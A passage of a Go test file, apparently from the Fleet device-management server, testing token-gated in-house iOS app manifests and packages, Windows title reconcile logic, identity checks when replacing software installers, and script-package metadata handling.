    </array>
  </dict>
</plist>`

	manifest, err := svc.GetInHouseAppManifest(ctx, 1, validToken)
	require.NoError(t, err)
	assert.Equal(t, expected, string(manifest))

	_, err = svc.GetInHouseAppManifest(ctx, 1, "ffffffff-ffff-ffff-ffff-ffffffffffff")
	require.Error(t, err)
	var permErr *fleet.PermissionError
	require.ErrorAs(t, err, &permErr)

	// Wrong-length token is rejected before a DB lookup happens.
	ds.GetInHouseAppInstallTokenMetadataFuncInvoked = false
	_, err = svc.GetInHouseAppManifest(ctx, 1, "short")
	require.Error(t, err)
	require.ErrorAs(t, err, &permErr)
	require.False(t, ds.GetInHouseAppInstallTokenMetadataFuncInvoked)

	_, err = svc.GetInHouseAppManifest(ctx, 2, validToken)
	require.Error(t, err)
	require.ErrorAs(t, err, &permErr)

	signer, _ := rsa.GenerateKey(rand.Reader, 2048)
	svc.config.S3.SoftwareInstallersBucket = "test-bucket"
	svc.config.S3.SoftwareInstallersCloudFrontSigner = signer
	signerURL := "https://example.cloudfront.net"

	s3Config := config.S3Config{
		SoftwareInstallersCloudFrontURL:                   signerURL,
		SoftwareInstallersCloudFrontURLSigningPublicKeyID: "ABC123XYZ",
		SoftwareInstallersCloudFrontSigner:                signer,
	}
	s3Store, err := s3.NewTestSoftwareInstallerStore(s3Config)
	require.NoError(t, err)
	svc.softwareInstallStore = s3Store

	manifest, err = svc.GetInHouseAppManifest(ctx, 1, validToken)
	require.NoError(t, err)
	require.Contains(t, string(manifest), signerURL)
}

// The device fetches the manifest and then the .ipa named inside it, so on a
// split-hostname deploy both URLs have to be the one Apple devices reach Fleet on.
func TestGetInHouseAppManifestAppleServerURL(t *testing.T) {
	ds := new(mock.Store)
	svc := newTestService(t, ds)
	ctx := context.Background()

	const validToken = "00000000-0000-0000-0000-000000000003"

	ds.AppConfigFunc = func(ctx context.Context) (*fleet.AppConfig, error) {
		return &fleet.AppConfig{
			ServerSettings: fleet.ServerSettings{ServerURL: "https://admin.example.com"},
			MDM:            fleet.MDM{AppleServerURL: "https://devices.example.com"},
		}, nil
	}
	ds.GetInHouseAppInstallTokenMetadataFunc = func(ctx context.Context, token string) (*fleet.InHouseAppInstallTokenMetadata, error) {
		return &fleet.InHouseAppInstallTokenMetadata{
			Token:           validToken,
			SoftwareTitleID: 1,
			TeamID:          0,
			HostID:          7,
			ExpiresAt:       time.Now().Add(time.Hour),
		}, nil
	}
	ds.GetInHouseAppMetadataByTeamAndTitleIDFunc = func(ctx context.Context, teamID *uint, titleID uint) (*fleet.SoftwareInstaller, error) {
		return &fleet.SoftwareInstaller{
			BundleIdentifier: "com.foo.bar",
			Version:          "1.2.3",
			SoftwareTitle:    "test in-house app",
			StorageID:        "123storageid",
		}, nil
	}

	manifest, err := svc.GetInHouseAppManifest(ctx, 1, validToken)
	require.NoError(t, err)
	assert.Contains(t, string(manifest),
		"<string>https://devices.example.com/api/latest/fleet/software/titles/1/in_house_app/"+validToken+"</string>")
	assert.NotContains(t, string(manifest), "admin.example.com")
}

func TestGetInHouseAppPackageTokenAuth(t *testing.T) {
	ds := new(mock.Store)
	svc := newTestService(t, ds)
	ctx := context.Background()

	const validToken = "00000000-0000-0000-0000-000000000002"

	ds.GetInHouseAppInstallTokenMetadataFunc = func(ctx context.Context, token string) (*fleet.InHouseAppInstallTokenMetadata, error) {
		if token == validToken {
			return &fleet.InHouseAppInstallTokenMetadata{
				Token:           validToken,
				SoftwareTitleID: 5,
				TeamID:          2,
				HostID:          7,
				ExpiresAt:       time.Now().Add(time.Hour),
			}, nil
		}
		return nil, &notFoundError{}
	}

	// Unknown token → permission error before the metadata mock would fire.
	_, err := svc.GetInHouseAppPackage(ctx, 5, "ffffffff-ffff-ffff-ffff-ffffffffffff")
	require.Error(t, err)
	var permErr *fleet.PermissionError
	require.ErrorAs(t, err, &permErr)
	require.False(t, ds.GetInHouseAppMetadataByTeamAndTitleIDFuncInvoked)

	_, err = svc.GetInHouseAppPackage(ctx, 99, validToken)
	require.Error(t, err)
	require.ErrorAs(t, err, &permErr)
	require.False(t, ds.GetInHouseAppMetadataByTeamAndTitleIDFuncInvoked)
}

func checkAuthErr(t *testing.T, shouldFail bool, err error) {
	t.Helper()
	if shouldFail {
		require.Error(t, err)
		var forbiddenError *authz.Forbidden
		require.ErrorAs(t, err, &forbiddenError)
	} else {
		require.NoError(t, err)
	}
}

// TestBatchNeedsWindowsTitleReconcile pins the predicate that decides whether a GitOps
// batch kicks the Windows title reconcile. A false negative here is invisible: the batch
// succeeds, the uninstall action stays hidden, and nothing surfaces until the periodic
// pass runs up to an hour later.
func TestBatchNeedsWindowsTitleReconcile(t *testing.T) {
	fmaID := uint(7)

	cases := []struct {
		name       string
		installers []*fleet.UploadSoftwareInstallerPayload
		want       bool
	}{
		{"empty batch", nil, false},
		{
			"custom installers only",
			[]*fleet.UploadSoftwareInstallerPayload{
				{Title: "Custom", Platform: "windows"},
				{Title: "Other", Platform: "darwin"},
			},
			false,
		},
		{
			"maintained app present",
			[]*fleet.UploadSoftwareInstallerPayload{
				{Title: "Custom", Platform: "windows"},
				{Title: "Granola", Platform: "windows", FleetMaintainedAppID: &fmaID},
			},
			true,
		},
		{
			// Deliberately still true: the platform is not part of the decision, since it
			// is not reliably populated this far down the batch payload chain and the
			// reconcile is a no-op for non-Windows apps anyway.
			"maintained app with no platform set",
			[]*fleet.UploadSoftwareInstallerPayload{
				{Title: "Granola", FleetMaintainedAppID: &fmaID},
			},
			true,
		},
		{
			"nil entries are skipped",
			[]*fleet.UploadSoftwareInstallerPayload{nil, {Title: "Custom"}},
			false,
		},
	}

	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			require.Equal(t, c.want, batchNeedsWindowsTitleReconcile(c.installers))
		})
	}
}

func newTestService(t *testing.T, ds fleet.Datastore) *Service {
	t.Helper()
	authorizer, err := authz.NewAuthorizer()
	require.NoError(t, err)
	defaultMockCustomHostVitalsValidation(ds)
	svc := &Service{
		Service: &svcmock.Service{VerifyMDMAppleConfiguredFunc: func(context.Context) error { return nil }},
		authz:   authorizer,
		ds:      ds,
		logger:  slog.New(slog.NewTextHandler(io.Discard, nil)),
	}
	return svc
}

// mockSoftwarePackagesFromMetadata wires GetSoftwarePackagesByTeamAndTitleID (used by the install
// precedence resolver) to return the single installer that GetSoftwareInstallerMetadataByTeamAndTitleID
// yields, so install-path unit tests keep their installer defined in one place.
func mockSoftwarePackagesFromMetadata(ds *mock.Store) {
	ds.GetSoftwarePackagesByTeamAndTitleIDFunc = func(ctx context.Context, teamID *uint, titleID uint) ([]*fleet.SoftwareInstaller, error) {
		si, err := ds.GetSoftwareInstallerMetadataByTeamAndTitleID(ctx, teamID, titleID, false)
		if err != nil {
			return nil, err
		}
		return []*fleet.SoftwareInstaller{si}, nil
	}
}

func newTestServiceWithMock(t *testing.T, ds fleet.Datastore) (*Service, *svcmock.Service) {
	t.Helper()
	authorizer, err := authz.NewAuthorizer()
	require.NoError(t, err)
	defaultMockCustomHostVitalsValidation(ds)
	baseSvc := new(svcmock.Service)
	svc := &Service{
		Service: baseSvc,
		authz:   authorizer,
		ds:      ds,
	}
	return svc, baseSvc
}

func TestUpdateSoftwareInstallerMatchesSoftwareIdentity(t *testing.T) {
	const (
		titleID           = uint(42)
		targetInstallerID = uint(2)
	)

	type testState struct {
		svc       *Service
		ds        *mock.Store
		ctx       context.Context
		installer *fleet.SoftwareInstaller
		teamID    uint
	}

	setup := func(t *testing.T, storedTitleName, filename, extension, platform, storageID string, packageIDs []string, multiplePackages bool) testState {
		t.Helper()
		ds := new(mock.Store)
		svc, baseSvc := newTestServiceWithMock(t, ds)
		teamID := uint(0)
		installer := &fleet.SoftwareInstaller{
			TeamID:          &teamID,
			TitleID:         new(titleID),
			Name:            filename,
			Extension:       extension,
			Version:         "0.9.0",
			Platform:        platform,
			PackageIDList:   strings.Join(packageIDs, ","),
			InstallerID:     targetInstallerID,
			InstallScript:   "install",
			UninstallScript: "uninstall",
			StorageID:       storageID,
			SoftwareTitle:   storedTitleName,
		}

		installerCount := 1
		firstInstaller := installer
		if multiplePackages {
			installerCount = 2
			firstInstaller = &fleet.SoftwareInstaller{
				TeamID:        &teamID,
				TitleID:       new(titleID),
				Name:          filename,
				Extension:     extension,
				Platform:      platform,
				InstallerID:   1,
				StorageID:     "first-installer-storage-id",
				SoftwareTitle: storedTitleName,
			}
			ds.GetSoftwarePackagesByTeamAndTitleIDFunc = func(ctx context.Context, gotTeamID *uint, gotTitleID uint) ([]*fleet.SoftwareInstaller, error) {
				require.Equal(t, &teamID, gotTeamID)
				require.Equal(t, titleID, gotTitleID)
				return []*fleet.SoftwareInstaller{firstInstaller, installer}, nil
			}
		}

		ds.ValidateEmbeddedSecretsFunc = func(context.Context, []string) error { return nil }
		ds.SoftwareTitleByIDFunc = func(ctx context.Context, gotTitleID uint, gotTeamID *uint, _ fleet.TeamFilter) (*fleet.SoftwareTitle, error) {
			require.Equal(t, titleID, gotTitleID)
			require.Equal(t, &teamID, gotTeamID)
			return &fleet.SoftwareTitle{
				ID:                      titleID,
				Name:                    storedTitleName,
				SoftwareInstallersCount: installerCount,
			}, nil
		}
		ds.GetSoftwareInstallerMetadataByTeamAndTitleIDFunc = func(ctx context.Context, gotTeamID *uint, gotTitleID uint, withScripts bool) (*fleet.SoftwareInstaller, error) {
			require.Equal(t, &teamID, gotTeamID)
			require.Equal(t, titleID, gotTitleID)
			require.True(t, withScripts)
			return firstInstaller, nil
		}
		ds.GetSoftwareInstallerMetadataByTeamTitleAndInstallerIDFunc = func(ctx context.Context, gotTeamID *uint, gotTitleID, gotInstallerID uint, withScripts bool) (*fleet.SoftwareInstaller, error) {
			require.Equal(t, &teamID, gotTeamID)
			require.Equal(t, titleID, gotTitleID)
			require.Equal(t, targetInstallerID, gotInstallerID)
			require.True(t, withScripts)
			return installer, nil
		}
		ds.SaveInstallerUpdatesFunc = func(ctx context.Context, payload *fleet.UpdateSoftwareInstallerPayload) error {
			require.Equal(t, targetInstallerID, payload.InstallerID)
			installer.Name = payload.Filename
			installer.Version = payload.Version
			installer.PackageIDList = strings.Join(payload.PackageIDs, ",")
			installer.UpgradeCode = payload.UpgradeCode
			installer.StorageID = payload.StorageID
			return nil
		}
		ds.ProcessInstallerUpdateSideEffectsFunc = func(ctx context.Context, installerID uint, metadataUpdated, packageUpdated bool) error {
			require.Equal(t, targetInstallerID, installerID)
			require.True(t, metadataUpdated)
			require.True(t, packageUpdated)
			return nil
		}
		ds.GetSummaryHostSoftwareInstallsFunc = func(ctx context.Context, installerID uint) (*fleet.SoftwareInstallerStatusSummary, error) {
			require.Equal(t, targetInstallerID, installerID)
			return nil, nil
		}
		baseSvc.NewActivityFunc = func(context.Context, *fleet.User, fleet.ActivityDetails) error { return nil }

		store := &mocksoftware.SoftwareInstallerStore{
			ExistsFunc: func(context.Context, string) (bool, error) { return false, nil },
			PutFunc:    func(context.Context, string, io.ReadSeeker) error { return nil },
		}
		svc.softwareInstallStore = store

		ctx := authz_ctx.NewContext(t.Context(), &authz_ctx.AuthorizationContext{})
		ctx = viewer.NewContext(ctx, viewer.Viewer{
			User: &fleet.User{ID: 1, GlobalRole: new(fleet.RoleAdmin)},
		})
		return testState{svc: svc, ds: ds, ctx: ctx, installer: installer, teamID: teamID}
	}

	readInstaller := func(t *testing.T, path string) ([]byte, string) {
		t.Helper()
		contents, err := os.ReadFile(path)
		require.NoError(t, err)
		sum := sha256.Sum256(contents)
		return contents, hex.EncodeToString(sum[:])
	}

	newReplacement := func(t *testing.T, contents []byte) *fleet.TempFileReader {
		t.Helper()
		// XAR and MSI readers ignore trailing data, giving this test a distinct package hash
		// while preserving the installer's extracted software identity.
		replacement := append(bytes.Clone(contents), '\n')
		tfr, err := fleet.NewTempFileReader(bytes.NewReader(replacement), t.TempDir)
		require.NoError(t, err)
		t.Cleanup(func() { require.NoError(t, tfr.Close()) })
		return tfr
	}

	t.Run("bundle identifier allows a different title name on a targeted package", func(t *testing.T) {
		contents, storageID := readInstaller(t, "testdata/dummy_installer.pkg")
		state := setup(t, "Dummy App", "dummy_installer.pkg", "pkg", "darwin", storageID, []string{"com.example.dummy"}, true)
		state.ds.GetExistingSoftwareInstallerTitleIDFunc = func(ctx context.Context, payload *fleet.UploadSoftwareInstallerPayload) (uint, error) {
			require.Equal(t, "DummyApp", payload.Title)
			require.Equal(t, "apps", payload.Source)
			require.Equal(t, "com.example.dummy", payload.BundleIdentifier)
			return titleID, nil
		}

		updated, err := state.svc.UpdateSoftwareInstaller(state.ctx, &fleet.UpdateSoftwareInstallerPayload{
			TitleID:       titleID,
			TeamID:        &state.teamID,
			InstallerID:   targetInstallerID,
			Filename:      "dummy_installer.pkg",
			InstallerFile: newReplacement(t, contents),
		})
		require.NoError(t, err)
		require.Equal(t, targetInstallerID, updated.InstallerID)
		require.NotEqual(t, storageID, updated.StorageID)
		require.Equal(t, "1.0.0", updated.Version)
		require.True(t, state.ds.SaveInstallerUpdatesFuncInvoked)
	})

	t.Run("rejects patch controls on a non-FMA installer", func(t *testing.T) {
		state := setup(t, "Dummy App", "dummy_installer.pkg", "pkg", "darwin", "dummy-storage", []string{"com.example.dummy"}, false)
		_, err := state.svc.UpdateSoftwareInstaller(state.ctx, &fleet.UpdateSoftwareInstallerPayload{
			TitleID: titleID,
			TeamID:  &state.teamID,
			Patch:   new(true),
		})
		require.ErrorContains(t, err, `"patch", "patch_when_closed", "notify_before_patching", and "patch_deadline" are only available for Fleet-maintained apps.`)

		_, err = state.svc.UpdateSoftwareInstaller(state.ctx, &fleet.UpdateSoftwareInstallerPayload{
			TitleID:       titleID,
			TeamID:        &state.teamID,
			PatchDeadline: new(true),
		})
		require.ErrorContains(t, err, `"patch_deadline" are only available for Fleet-maintained apps.`)
	})

	t.Run("upgrade code allows a different title name", func(t *testing.T) {
		contents, storageID := readInstaller(t, "../../../server/service/testdata/software-installers/fleet-osquery.msi")
		state := setup(t, "Fleet agent", "fleet-osquery.msi", "msi", "windows", storageID, []string{"{70A53353-01E5-424B-8819-ED882B3805D9}"}, false)
		state.ds.GetExistingSoftwareInstallerTitleIDFunc = func(ctx context.Context, payload *fleet.UploadSoftwareInstallerPayload) (uint, error) {
			require.Equal(t, "Fleet osquery", payload.Title)
			require.Equal(t, "programs", payload.Source)
			require.NotEmpty(t, payload.UpgradeCode)
			return titleID, nil
		}

		updated, err := state.svc.UpdateSoftwareInstaller(state.ctx, &fleet.UpdateSoftwareInstallerPayload{
			TitleID:       titleID,
			TeamID:        &state.teamID,
			Filename:      "fleet-osquery.msi",
			InstallerFile: newReplacement(t, contents),
		})
		require.NoError(t, err)
		require.NotEqual(t, storageID, updated.StorageID)
		require.Equal(t, "1.0.0", updated.Version)
	})

	for _, tt := range []struct {
		name            string
		resolvedTitleID uint
		resolveErr      error
	}{
		{name: "not found", resolveErr: &notFoundError{}},
		{name: "different title", resolvedTitleID: titleID + 1},
	} {
		t.Run("different software is rejected when "+tt.name, func(t *testing.T) {
			contents, storageID := readInstaller(t, "testdata/dummy_installer.pkg")
			state := setup(t, "Dummy App", "dummy_installer.pkg", "pkg", "darwin", storageID, []string{"com.example.dummy"}, false)
			state.ds.GetExistingSoftwareInstallerTitleIDFunc = func(context.Context, *fleet.UploadSoftwareInstallerPayload) (uint, error) {
				return tt.resolvedTitleID, tt.resolveErr
			}

			_, err := state.svc.UpdateSoftwareInstaller(state.ctx, &fleet.UpdateSoftwareInstallerPayload{
				TitleID:       titleID,
				TeamID:        &state.teamID,
				Filename:      "dummy_installer.pkg",
				InstallerFile: newReplacement(t, contents),
			})
			require.ErrorContains(t, err, "The selected package is for different software.")
			require.False(t, state.ds.SaveInstallerUpdatesFuncInvoked)
			require.Equal(t, storageID, state.installer.StorageID)
		})
	}

	t.Run("different upgrade code is rejected", func(t *testing.T) {
		contents, storageID := readInstaller(t, "../../../server/service/testdata/software-installers/fleet-osquery.msi")
		state := setup(t, "Fleet agent", "fleet-osquery.msi", "msi", "windows", storageID, []string{"{70A53353-01E5-424B-8819-ED882B3805D9}"}, false)
		state.ds.GetExistingSoftwareInstallerTitleIDFunc = func(ctx context.Context, payload *fleet.UploadSoftwareInstallerPayload) (uint, error) {
			require.NotEmpty(t, payload.UpgradeCode)
			return 0, &notFoundError{}
		}

		_, err := state.svc.UpdateSoftwareInstaller(state.ctx, &fleet.UpdateSoftwareInstallerPayload{
			TitleID:       titleID,
			TeamID:        &state.teamID,
			Filename:      "fleet-osquery.msi",
			InstallerFile: newReplacement(t, contents),
		})
		require.ErrorContains(t, err, "The selected package is for different software.")
		require.False(t, state.ds.SaveInstallerUpdatesFuncInvoked)
		require.Equal(t, storageID, state.installer.StorageID)
	})

	t.Run("extension mismatch takes precedence", func(t *testing.T) {
		_, storageID := readInstaller(t, "testdata/dummy_installer.pkg")
		msiContents, _ := readInstaller(t, "../../../server/service/testdata/software-installers/fleet-osquery.msi")
		state := setup(t, "Dummy App", "dummy_installer.pkg", "pkg", "darwin", storageID, []string{"com.example.dummy"}, false)
		state.ds.GetExistingSoftwareInstallerTitleIDFunc = func(context.Context, *fleet.UploadSoftwareInstallerPayload) (uint, error) {
			t.Fatal("identity resolver must not run before the extension check")
			return 0, nil
		}

		_, err := state.svc.UpdateSoftwareInstaller(state.ctx, &fleet.UpdateSoftwareInstallerPayload{
			TitleID:       titleID,
			TeamID:        &state.teamID,
			Filename:      "fleet-osquery.msi",
			InstallerFile: newReplacement(t, msiContents),
		})
		require.ErrorContains(t, err, "The selected package is for a different file type.")
		require.False(t, state.ds.GetExistingSoftwareInstallerTitleIDFuncInvoked)
	})

	t.Run("non-file edit does not resolve identity", func(t *testing.T) {
		_, storageID := readInstaller(t, "testdata/dummy_installer.pkg")
		state := setup(t, "Dummy App", "dummy_installer.pkg", "pkg", "darwin", storageID, []string{"com.example.dummy"}, false)
		state.ds.GetExistingSoftwareInstallerTitleIDFunc = func(context.Context, *fleet.UploadSoftwareInstallerPayload) (uint, error) {
			t.Fatal("identity resolver must not run without a replacement file")
			return 0, nil
		}
		state.ds.UpdateInstallerSelfServiceFlagFunc = func(ctx context.Context, selfService bool, installerID uint) error {
			require.True(t, selfService)
			require.Equal(t, targetInstallerID, installerID)
			state.installer.SelfService = selfService
			return nil
		}

		updated, err := state.svc.UpdateSoftwareInstaller(state.ctx, &fleet.UpdateSoftwareInstallerPayload{
			TitleID:     titleID,
			TeamID:      &state.teamID,
			SelfService: new(true),
		})
		require.NoError(t, err)
		require.Equal(t, targetInstallerID, updated.InstallerID)
		require.True(t, updated.SelfService)
		require.False(t, state.ds.GetExistingSoftwareInstallerTitleIDFuncInvoked)
	})

	t.Run("same-named package with an unresolved identity is accepted via the name fallback", func(t *testing.T) {
		// A same-named Windows MSI whose upgrade_code changed resolves to not-found by identity; the
		// name fallback must still accept it.
		contents, storageID := readInstaller(t, "../../../server/service/testdata/software-installers/fleet-osquery.msi")
		state := setup(t, "Fleet osquery", "fleet-osquery.msi", "msi", "windows", storageID, []string{"{70A53353-01E5-424B-8819-ED882B3805D9}"}, false)
		state.ds.GetExistingSoftwareInstallerTitleIDFunc = func(ctx context.Context, payload *fleet.UploadSoftwareInstallerPayload) (uint, error) {
			require.Equal(t, "Fleet osquery", payload.Title)
			return 0, &notFoundError{}
		}

		updated, err := state.svc.UpdateSoftwareInstaller(state.ctx, &fleet.UpdateSoftwareInstallerPayload{
			TitleID:       titleID,
			TeamID:        &state.teamID,
			Filename:      "fleet-osquery.msi",
			InstallerFile: newReplacement(t, contents),
		})
		require.NoError(t, err)
		require.NotEqual(t, storageID, updated.StorageID)
		require.True(t, state.ds.SaveInstallerUpdatesFuncInvoked)
	})

	t.Run("different software is rejected on a targeted multi-package installer", func(t *testing.T) {
		contents, storageID := readInstaller(t, "testdata/dummy_installer.pkg")
		state := setup(t, "Different Osquery Name", "dummy_installer.pkg", "pkg", "darwin", storageID, []string{"com.example.dummy"}, true)
		state.ds.GetExistingSoftwareInstallerTitleIDFunc = func(context.Context, *fleet.UploadSoftwareInstallerPayload) (uint, error) {
			return titleID + 1, nil // resolves to a different title
		}

		_, err := state.svc.UpdateSoftwareInstaller(state.ctx, &fleet.UpdateSoftwareInstallerPayload{
			TitleID:       titleID,
			TeamID:        &state.teamID,
			InstallerID:   targetInstallerID,
			Filename:      "dummy_installer.pkg",
			InstallerFile: newReplacement(t, contents),
		})
		require.ErrorContains(t, err, "The selected package is for different software.")
		require.True(t, state.ds.GetSoftwarePackagesByTeamAndTitleIDFuncInvoked)
		require.False(t, state.ds.SaveInstallerUpdatesFuncInvoked)
		require.Equal(t, storageID, state.installer.StorageID)
	})

	t.Run("fleet-maintained app rejects a file change with the FMA message before identity resolution", func(t *testing.T) {
		contents, storageID := readInstaller(t, "../../../server/service/testdata/software-installers/EchoApp.pkg")
		state := setup(t, "Dummy App", "dummy_installer.pkg", "pkg", "darwin", storageID, []string{"com.example.dummy"}, false)
		fmaID := uint(7)
		state.installer.FleetMaintainedAppID = &fmaID
		state.ds.GetExistingSoftwareInstallerTitleIDFunc = func(context.Context, *fleet.UploadSoftwareInstallerPayload) (uint, error) {
			t.Fatal("identity resolver must not run for a fleet-maintained app")
			return 0, nil
		}

		_, err := state.svc.UpdateSoftwareInstaller(state.ctx, &fleet.UpdateSoftwareInstallerPayload{
			TitleID:       titleID,
			TeamID:        &state.teamID,
			Filename:      "echoapp.pkg",
			InstallerFile: newReplacement(t, contents),
		})
		require.ErrorContains(t, err, "The package can't be changed for Fleet-maintained apps.")
		require.False(t, state.ds.GetExistingSoftwareInstallerTitleIDFuncInvoked)
		require.False(t, state.ds.SaveInstallerUpdatesFuncInvoked)
	})

	t.Run("identity resolving to a different title is rejected even when the name matches", func(t *testing.T) {
		// Guards the wrong-software overwrite: the title name equals the uploaded package's extracted
		// name ("DummyApp"), but its identity resolves to a different title, so it must be rejected.
		contents, storageID := readInstaller(t, "testdata/dummy_installer.pkg")
		state := setup(t, "DummyApp", "dummy_installer.pkg", "pkg", "darwin", storageID, []string{"com.example.dummy"}, false)
		state.ds.GetExistingSoftwareInstallerTitleIDFunc = func(context.Context, *fleet.UploadSoftwareInstallerPayload) (uint, error) {
			return titleID + 1, nil // resolves to a different existing title
		}

		_, err := state.svc.UpdateSoftwareInstaller(state.ctx, &fleet.UpdateSoftwareInstallerPayload{
			TitleID:       titleID,
			TeamID:        &state.teamID,
			Filename:      "dummy_installer.pkg",
			InstallerFile: newReplacement(t, contents),
		})
		require.ErrorContains(t, err, "The selected package is for different software.")
		require.False(t, state.ds.SaveInstallerUpdatesFuncInvoked)
		require.Equal(t, storageID, state.installer.StorageID)
	})

	t.Run("targeted installer upgrade code accepts a renamed title without a title lookup", func(t *testing.T) {
		// A sibling MSI whose own upgrade_code differs from the title's: the title lookup can't see it
		// (returns not-found), and the title was renamed so the name fallback also fails — but the
		// edited installer's own upgrade_code matches, so the fast path accepts without hitting the DB.
		contents, storageID := readInstaller(t, "../../../server/service/testdata/software-installers/fleet-osquery.msi")
		state := setup(t, "Renamed osquery title", "fleet-osquery.msi", "msi", "windows", storageID, []string{"{70A53353-01E5-424B-8819-ED882B3805D9}"}, false)
		state.installer.UpgradeCode = "{B681CB20-107E-428A-9B14-2D3C1AFED244}" // fleet-osquery.msi's own upgrade code
		state.ds.GetExistingSoftwareInstallerTitleIDFunc = func(context.Context, *fleet.UploadSoftwareInstallerPayload) (uint, error) {
			t.Fatal("title lookup must be skipped when the upgrade code fast path matches")
			return 0, nil
		}

		updated, err := state.svc.UpdateSoftwareInstaller(state.ctx, &fleet.UpdateSoftwareInstallerPayload{
			TitleID:       titleID,
			TeamID:        &state.teamID,
			Filename:      "fleet-osquery.msi",
			InstallerFile: newReplacement(t, contents),
		})
		require.NoError(t, err)
		require.NotEqual(t, storageID, updated.StorageID)
		require.False(t, state.ds.GetExistingSoftwareInstallerTitleIDFuncInvoked)
		require.True(t, state.ds.SaveInstallerUpdatesFuncInvoked)
	})

	t.Run("a datastore error resolving identity is propagated", func(t *testing.T) {
		contents, storageID := readInstaller(t, "testdata/dummy_installer.pkg")
		state := setup(t, "Dummy App", "dummy_installer.pkg", "pkg", "darwin", storageID, []string{"com.example.dummy"}, false)
		state.ds.GetExistingSoftwareInstallerTitleIDFunc = func(context.Context, *fleet.UploadSoftwareInstallerPayload) (uint, error) {
			return 0, errors.New("datastore boom")
		}

		_, err := state.svc.UpdateSoftwareInstaller(state.ctx, &fleet.UpdateSoftwareInstallerPayload{
			TitleID:       titleID,
			TeamID:        &state.teamID,
			Filename:      "dummy_installer.pkg",
			InstallerFile: newReplacement(t, contents),
		})
		require.ErrorContains(t, err, "resolving title for updated installer")
		require.False(t, state.ds.SaveInstallerUpdatesFuncInvoked)
	})

	t.Run("name-only package resolving to a different title falls through to the name check", func(t *testing.T) {
		// A name-only package (no bundle id / upgrade code): the resolver's name branch has no
		// LIMIT/ORDER BY and can match multiple same-named titles ambiguously, so a "different title"
		// result must not reject on its own — it falls through to the name check, which matches here.
		contents, storageID := readInstaller(t, "../../../server/service/testdata/software-installers/vim.deb")
		state := setup(t, "vim", "vim.deb", "deb", "linux", storageID, []string{"vim"}, false)
		state.ds.GetExistingSoftwareInstallerTitleIDFunc = func(context.Context, *fleet.UploadSoftwareInstallerPayload) (uint, error) {
			return titleID + 1, nil // ambiguous name-only match returns another same-named title
		}

		updated, err := state.svc.UpdateSoftwareInstaller(state.ctx, &fleet.UpdateSoftwareInstallerPayload{
			TitleID:       titleID,
			TeamID:        &state.teamID,
			Filename:      "vim.deb",
			InstallerFile: newReplacement(t, contents),
		})
		require.NoError(t, err)
		require.NotEqual(t, storageID, updated.StorageID)
		require.True(t, state.ds.SaveInstallerUpdatesFuncInvoked)
	})
}

// Software installer and setup-experience uploads validate referenced custom
// host vitals, so mock-backed tests that don't care about it needn't stub it.
func defaultMockCustomHostVitalsValidation(ds fleet.Datastore) {
	if mockDS, ok := ds.(*mock.Store); ok && mockDS.ValidateReferencedCustomHostVitalsFunc == nil {
		mockDS.ValidateReferencedCustomHostVitalsFunc = func(ctx context.Context, documents []string) error { return nil }
	}
}

func TestAddScriptPackageMetadata(t *testing.T) {
	t.Parallel()
	ctx := context.Background()
	svc := newTestService(t, nil)

	t.Run("valid shell script", func(t *testing.T) {
		scriptContents := "#!/bin/bash\necho 'Installing software'\n"
		tmpFile, err := os.CreateTemp(t.TempDir(), "test-*.sh")
		require.NoError(t, err)
		defer tmpFile.Close()
		_, err = tmpFile.WriteString(scriptContents)
		require.NoError(t, err)

		tfr, err := fleet.NewKeepFileReader(tmpFile.Name())
		require.NoError(t, err)
		defer tfr.Close()

		payload := &fleet.UploadSoftwareInstallerPayload{
			InstallerFile: tfr,
			Filename:      "install-app.sh",
		}

		err = svc.addScriptPackageMetadata(ctx, payload, "sh")
		require.NoError(t, err)
		require.Equal(t, "install-app", payload.Title)
		require.Equal(t, "", payload.Version)
		require.Equal(t, scriptContents, payload.InstallScript)
		require.Equal(t, "linux", payload.Platform)
		require.Equal(t, "sh_packages", payload.Source)
		require.Empty(t, payload.BundleIdentifier)
		require.Empty(t, payload.PackageIDs)
		require.NotEmpty(t, payload.StorageID)
		require.Equal(t, "sh", payload.Extension)
	})

	t.Run("shell script with CRLF line endings is normalized", func(t *testing.T) {
		scriptContents := "#!/bin/bash\r\necho 'Installing software'\r\n"
		tmpFile, err := os.CreateTemp(t.TempDir(), "test-*.sh")
		require.NoError(t, err)
		defer tmpFile.Close()
		_, err = tmpFile.WriteString(scriptContents)
		require.NoError(t, err)

		tfr, err := fleet.NewKeepFileReader(tmpFile.Name())
		require.NoError(t, err)
		defer tfr.Close()

		payload := &fleet.UploadSoftwareInstallerPayload{
			InstallerFile: tfr,
			Filename:      "install-app.sh",
		}

		err = svc.addScriptPackageMetadata(ctx, payload, "sh")
		require.NoError(t, err)
		require.Equal(t, "#!/bin/bash\necho 'Installing software'\n", payload.InstallScript)
		require.NotContains(t, payload.InstallScript, "\r")
	})

	// addMetadataToSoftwarePayload picks the script-package branch off the
	// filename's extension, so an uppercase one has to route there too.
	t.Run("uppercase extension still routes to script package", func(t *testing.T) {
		tmpFile, err := os.CreateTemp(t.TempDir(), "test-*.sh")
		require.NoError(t, err)
		defer tmpFile.Close()
		_, err = tmpFile.WriteString("#!/bin/bash\necho 'Installing software'\n")
		require.NoError(t, err)

		tfr, err := fleet.NewKeepFileReader(tmpFile.Name())
		require.NoError(t, err)
		defer tfr.Close()

		payload := &fleet.UploadSoftwareInstallerPayload{
			InstallerFile: tfr,
			Filename:      "install-app.SH",
		}

		ext, err := svc.addMetadataToSoftwarePayload(ctx, payload, false)
		require.NoError(t, err)
		require.Equal(t, "sh", ext)
		require.Equal(t, "sh_packages", payload.Source)
		require.Equal(t, "linux", payload.Platform)
	})

	t.Run("ipa with oversized Info.plist is a bad request", func(t *testing.T) {
		// Valid plist padded past the Info.plist cap; it compresses to a few
		// hundred bytes, which is what the upload size limit sees.
		plist := `<?xml version="1.0" encoding="UTF-8"?><plist version="1.0"><dict>` +
			`<key>CFBundleIdentifier</key><string>com.example.big</string>` +
			`<key>LSRequiresIPhoneOS</key><true/></dict></plist><!-- ` + strings.Repeat("x", 300<<10) + ` -->`
		var ipa bytes.Buffer
		zw := zip.NewWriter(&ipa)
		w, err := zw.Create("Payload/Big.app/Info.plist")
		require.NoError(t, err)
		_, err = w.Write([]byte(plist))
		require.NoError(t, err)
		require.NoError(t, zw.Close())

		tmpFile, err := os.CreateTemp(t.TempDir(), "test-*.ipa")
		require.NoError(t, err)
		defer tmpFile.Close()
		_, err = tmpFile.Write(ipa.Bytes())
		require.NoError(t, err)

		tfr, err := fleet.NewKeepFileReader(tmpFile.Name())
		require.NoError(t, err)
